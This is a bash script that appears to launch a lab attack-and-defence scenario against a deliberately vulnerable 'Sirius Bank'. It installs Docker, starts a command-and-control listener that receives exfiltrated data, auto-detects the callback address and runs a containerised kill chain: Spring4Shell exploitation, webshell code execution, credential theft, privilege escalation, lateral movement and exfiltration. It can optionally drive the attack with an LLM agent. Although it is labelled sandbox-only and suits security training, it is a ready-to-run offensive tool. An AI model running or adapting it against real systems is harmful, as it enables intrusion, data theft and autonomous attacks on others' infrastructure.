#!/usr/bin/env bash
# =============================================================================
# Sirius Bank — portable attacker + C2, "drop onto any Ubuntu and run".
# =============================================================================
# Turns this box into BOTH the attacker and the off-cluster C2/exfil listener,
# then fires the full Sirius kill chain at the vulnerable bank:
#
#   recon -> Spring4Shell (CVE-2022-22965) -> webshell RCE -> discovery ->
#   app DB creds -> USER flag -> drain the VIP -> privesc (root/SYSTEM) ->
#   ROOT flag + DBA creds -> lateral move to the DB host -> DB flag -> exfil.
# Works against every build: Kubernetes, Docker, Swarm, Linux VM, Windows.
#
# The exfil lands HERE (this box), so the api pod's outbound connection is a
# real egress OUT of the cluster to an external host.
#
# USAGE
#   sudo ./attack.sh --target http://<bank-web-endpoint>
#   TARGET_URL=http://<bank> ANTHROPIC_API_KEY=sk-ant-... ./attack.sh   # LLM mode
#   ./attack.sh --target http://<bank> --scripted                       # force scripted
#   ./attack.sh --stop                                                  # tear down C2
#
# REQUIREMENTS
#   * Ubuntu (or any apt/systemd Linux) with internet access to pull the image.
#   * This box must be reachable FROM the cluster nodes on $C2_PORT (default 9000)
#     — that's the exfil path. On your own infra that's a security-group rule.
#
# SANDBOX / DEMO ONLY. Run this only against the lab bank you control.
# =============================================================================
set -euo pipefail

# ---- configuration (env or flags) -------------------------------------------
TARGET_URL="${TARGET_URL:-}"
IMAGE="${IMAGE:-docker.io/chiangyaw/sirius:latest}"
C2_PORT="${C2_PORT:-9000}"
C2_HOST="${C2_HOST:-}"            # auto-detected below if empty
C2_NAME="${C2_NAME:-sirius-c2}"
C2_ENV="${C2_ENV:-}"              # scenario c2.env (flag hashes) for scoring
SIRIUS_MODEL="${SIRIUS_MODEL:-claude-opus-4-8}"
ANTHROPIC_API_KEY="${ANTHROPIC_API_KEY:-}"
SCRIPTED=0
STOP=0

usage() {
  cat <<'USAGE'
Sirius Bank — portable attacker + C2 ("drop onto any Ubuntu and run").
Fires the full kill chain at the bank and lands the exfil on THIS box.

Usage:
  sudo ./attack.sh --target http://<bank-web-endpoint>
  TARGET_URL=http://<bank> ANTHROPIC_API_KEY=sk-ant-... ./attack.sh   # LLM mode
  ./attack.sh --target http://<bank> --scripted                       # scripted
  ./attack.sh --stop                                                  # tear down C2

Options / env:
  --target, -t URL   bank web endpoint (or env TARGET_URL)      [required]
  --c2-host IP       address the api pod calls back to (env C2_HOST)
                     [default: auto-detected default-route source IP]
  --c2-port N        C2 listen port (env C2_PORT)               [default: 9000]
  --image REF        sirius image (env IMAGE)   [default: docker.io/chiangyaw/sirius:latest]
  --c2-env FILE      scenario c2.env (flag hashes) so the C2 scores flags
  --scripted         force the deterministic attacker (no LLM)
  --stop             stop/remove the local C2 container and exit
  -h, --help         this help

Requires: apt/systemd Linux + internet (to pull the image). The cluster nodes
must be able to reach this box on the C2 port (that is the exfil path).
SANDBOX / DEMO ONLY.
USAGE
  exit "${1:-0}"
}

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target|-t)   TARGET_URL="$2"; shift 2 ;;
    --target=*)    TARGET_URL="${1#*=}"; shift ;;
    --c2-host)     C2_HOST="$2"; shift 2 ;;
    --c2-port)     C2_PORT="$2"; shift 2 ;;
    --image)       IMAGE="$2"; shift 2 ;;
    --c2-env)      C2_ENV="$2"; shift 2 ;;
    --scripted)    SCRIPTED=1; shift ;;
    --stop)        STOP=1; shift ;;
    -h|--help)     usage 0 ;;
    *) echo "unknown argument: $1" >&2; usage 1 ;;
  esac
done

# ---- colours / logging ------------------------------------------------------
if [[ -t 1 ]]; then C_B=$'\033[1;35m'; C_R=$'\033[1;31m'; C_Y=$'\033[33m'; C_0=$'\033[0m'
else C_B=""; C_R=""; C_Y=""; C_0=""; fi
say()  { echo "${C_B}[attack.sh]${C_0} $*"; }
warn() { echo "${C_Y}[attack.sh] WARN:${C_0} $*" >&2; }
die()  { echo "${C_R}[attack.sh] ERROR:${C_0} $*" >&2; exit 1; }

# root/sudo helper — we run docker via sudo so freshly-added group membership
# (which needs a re-login) is never an issue.
if [[ "$(id -u)" -eq 0 ]]; then SUDO=""; else SUDO="sudo"; fi
command -v "${SUDO:-true}" >/dev/null 2>&1 || die "need root or sudo to manage docker"
DOCKER="$SUDO docker"

# ---- docker installation (idempotent) ---------------------------------------
ensure_docker() {
  if command -v docker >/dev/null 2>&1; then return; fi
  say "docker not found — installing (apt)..."
  command -v apt-get >/dev/null 2>&1 || die "no apt-get; install docker manually then re-run"
  $SUDO apt-get update -y
  $SUDO DEBIAN_FRONTEND=noninteractive apt-get install -y docker.io
  $SUDO systemctl enable --now docker
}

# ---- teardown ---------------------------------------------------------------
if [[ "$STOP" -eq 1 ]]; then
  ensure_docker
  say "stopping C2 container '${C2_NAME}'..."
  $DOCKER rm -f "$C2_NAME" >/dev/null 2>&1 || true
  say "done."
  exit 0
fi

# ---- validation -------------------------------------------------------------
[[ -n "$TARGET_URL" ]] || { echo "TARGET_URL is required (use --target http://<bank>)"; usage 1; }
TARGET_URL="${TARGET_URL%/}"   # strip trailing slash

ensure_docker

# Detect the IP the cluster will call back to (source addr on the default route).
detect_ip() {
  ip -4 route get 1.1.1.1 2>/dev/null \
    | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}'
}
if [[ -z "$C2_HOST" ]]; then
  C2_HOST="$(detect_ip || true)"
  [[ -n "${C2_HOST:-}" ]] || C2_HOST="$(hostname -I 2>/dev/null | awk '{print $1}')"
fi
[[ -n "${C2_HOST:-}" ]] || die "could not auto-detect this host's IP; pass --c2-host <ip>"
C2_URL="http://${C2_HOST}:${C2_PORT}"

say "target : ${TARGET_URL}"
say "c2     : ${C2_URL}  (exfil lands on this box)"
if [[ -n "$ANTHROPIC_API_KEY" && "$SCRIPTED" -eq 0 ]]; then
  say "mode   : LLM agent (${SIRIUS_MODEL})"
else
  say "mode   : scripted (deterministic)"
fi

# ---- pull image -------------------------------------------------------------
say "pulling ${IMAGE}..."
$DOCKER pull "$IMAGE"

# ---- start the C2 / exfil listener on this box ------------------------------
if $DOCKER ps --format '{{.Names}}' | grep -qx "$C2_NAME"; then
  say "C2 '${C2_NAME}' already running."
else
  $DOCKER rm -f "$C2_NAME" >/dev/null 2>&1 || true
  say "starting C2 listener on :${C2_PORT}..."
  C2_ARGS=()
  if [[ -n "$C2_ENV" ]]; then
    [[ -f "$C2_ENV" ]] || die "--c2-env file not found: $C2_ENV"
    C2_ARGS+=(--env-file "$C2_ENV")
  else
    warn "no --c2-env given: the C2 will receive loot but cannot score flags"
  fi
  $DOCKER run -d --name "$C2_NAME" --restart=unless-stopped "${C2_ARGS[@]}" \
    -p "${C2_PORT}:9000" "$IMAGE" c2 >/dev/null
  sleep 2
fi

# ---- preflight reachability -------------------------------------------------
# curl may not be on the host; borrow it from the image (curl is baked in).
hcurl() { $DOCKER run --rm --network host --entrypoint curl "$IMAGE" "$@"; }

say "preflight: checking bank reachability (${TARGET_URL}/api/health)..."
if hcurl -fsS --max-time 8 "${TARGET_URL}/api/health" >/dev/null 2>&1; then
  say "  bank is reachable."
else
  warn "could not reach ${TARGET_URL}/api/health from this box."
  warn "the attack may fail — verify the bank endpoint and network path."
fi

say "preflight: checking C2 listener locally..."
if hcurl -fsS --max-time 5 "http://127.0.0.1:${C2_PORT}/" >/dev/null 2>&1; then
  say "  C2 is up."
else
  warn "local C2 check failed; continuing anyway."
fi
warn "the api pod must be able to reach ${C2_URL} for exfil — ensure the cluster"
warn "nodes' egress + this box's firewall allow inbound ${C2_PORT}/tcp."

# ---- fire the kill chain ----------------------------------------------------
echo
say "launching the kill chain..."
echo
ATTACK_ENV=(-e "TARGET_URL=${TARGET_URL}" -e "C2_URL=${C2_URL}")
ATTACK_ARGS=(attack)
if [[ -n "$ANTHROPIC_API_KEY" && "$SCRIPTED" -eq 0 ]]; then
  ATTACK_ENV+=(-e "ANTHROPIC_API_KEY=${ANTHROPIC_API_KEY}" -e "SIRIUS_MODEL=${SIRIUS_MODEL}")
else
  [[ "$SCRIPTED" -eq 1 ]] && ATTACK_ARGS+=(--scripted)
fi

set +e
$DOCKER run --rm "${ATTACK_ENV[@]}" "$IMAGE" "${ATTACK_ARGS[@]}"
rc=$?
set -e

# ---- show what the C2 received ----------------------------------------------
echo
say "C2 listener log (exfil received on this box):"
echo "----------------------------------------------------------------------"
$DOCKER logs --tail 40 "$C2_NAME" 2>&1 || true
echo "----------------------------------------------------------------------"
hcurl -s --max-time 5 "http://127.0.0.1:${C2_PORT}/score" 2>/dev/null || true
echo
if [[ $rc -eq 0 ]]; then
  say "engagement complete. Stop the C2 with: $0 --stop"
else
  warn "attacker exited with code ${rc} — check the kill-chain output above."
fi
exit "$rc"
